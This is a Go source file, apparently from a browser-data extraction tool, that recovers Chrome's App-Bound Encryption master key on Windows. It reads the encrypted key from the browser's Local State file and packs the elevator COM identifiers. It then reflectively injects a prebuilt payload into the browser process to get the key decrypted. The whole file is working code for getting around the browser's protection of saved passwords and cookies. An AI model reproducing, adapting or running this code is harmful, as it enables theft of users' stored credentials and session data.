//go:build windows

package masterkey

import (
	"context"
	"encoding/base64"
	"encoding/binary"
	"errors"
	"fmt"
	"os"

	"github.com/tidwall/gjson"
	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/injector"
	"github.com/moond4rk/hackbrowserdata/internal/abe/payload"
	"github.com/moond4rk/hackbrowserdata/internal/log"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

const (
	envEncKeyB64 = "HBD_ABE_ENC_B64"
	envElevator  = "HBD_ABE_IDS"
)

var appbPrefix = []byte{'A', 'P', 'P', 'B'}

var errNoABEKey = errors.New("abe: Local State has no app_bound_encrypted_key")

type abeRetriever struct{}

func (abeRetriever) Version() Version { return V20 }

func (abeRetriever) Retrieve(_ context.Context, loc Locator) ([]byte, error) {
	// Non-ABE forks (Opera/Vivaldi/Yandex) carry no elevator; pre-v20 Chrome takes the errNoABEKey path below.
	if loc.ABE == nil {
		return nil, errNotApplicable
	}

	encKey, err := loadEncryptedKey(loc.LocalState)
	if errors.Is(err, errNoABEKey) {
		return nil, errNotApplicable
	}
	if err != nil {
		return nil, err
	}

	elevator, err := packElevator(loc.ABE)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	pl, err := payload.Get("amd64")
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	exePath, err := winapi.ExecutablePath(loc.Executable, loc.ExecutableFallbacks)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	env := map[string]string{
		envEncKeyB64: base64.StdEncoding.EncodeToString(encKey),
		envElevator:  base64.StdEncoding.EncodeToString(elevator),
	}

	inj := &injector.Reflective{}
	key, err := inj.Inject(exePath, pl, env)
	if err != nil {
		return nil, fmt.Errorf("abe: inject into %s: %w", exePath, err)
	}
	if len(key) != 32 {
		return nil, fmt.Errorf("abe: unexpected key length %d (want 32)", len(key))
	}
	log.Infof("abe: retrieved %s master key via reflective injection", loc.Executable)
	return key, nil
}

func loadEncryptedKey(localStatePath string) ([]byte, error) {
	if localStatePath == "" {
		return nil, errNoABEKey
	}
	data, err := os.ReadFile(localStatePath)
	if err != nil {
		return nil, fmt.Errorf("abe: read Local State: %w", err)
	}

	raw := gjson.GetBytes(data, "os_crypt.app_bound_encrypted_key")
	if !raw.Exists() {
		return nil, errNoABEKey
	}

	decoded, err := base64.StdEncoding.DecodeString(raw.String())
	if err != nil {
		return nil, fmt.Errorf("abe: base64 decode: %w", err)
	}
	if len(decoded) <= len(appbPrefix) {
		return nil, fmt.Errorf("abe: encrypted key too short: %d bytes", len(decoded))
	}
	for i, b := range appbPrefix {
		if decoded[i] != b {
			return nil, fmt.Errorf("abe: unexpected prefix: got %q, want %q",
				decoded[:len(appbPrefix)], appbPrefix)
		}
	}
	return decoded[len(appbPrefix):], nil
}

// packElevator writes the HBD_ABE_IDS blob that ParseElevator in abe_extractor.c reads: slot, count, CLSID, IIDs.
func packElevator(e *ABEElevator) ([]byte, error) {
	clsid, err := windows.GUIDFromString(e.CLSID)
	if err != nil {
		return nil, fmt.Errorf("elevator CLSID %q: %w", e.CLSID, err)
	}
	if len(e.IIDs) == 0 {
		return nil, fmt.Errorf("elevator %q has no IIDs", e.CLSID)
	}
	blob := []byte{e.Slot, byte(len(e.IIDs))}
	blob = append(blob, guidBytes(clsid)...)
	for _, s := range e.IIDs {
		iid, err := windows.GUIDFromString(s)
		if err != nil {
			return nil, fmt.Errorf("elevator IID %q: %w", s, err)
		}
		blob = append(blob, guidBytes(iid)...)
	}
	return blob, nil
}

// guidBytes uses the in-memory GUID layout, so the payload copies it straight into a GUID.
func guidBytes(g windows.GUID) []byte {
	b := make([]byte, 16)
	binary.LittleEndian.PutUint32(b[0:], g.Data1)
	binary.LittleEndian.PutUint16(b[4:], g.Data2)
	binary.LittleEndian.PutUint16(b[6:], g.Data3)
	copy(b[8:], g.Data4[:])
	return b
}
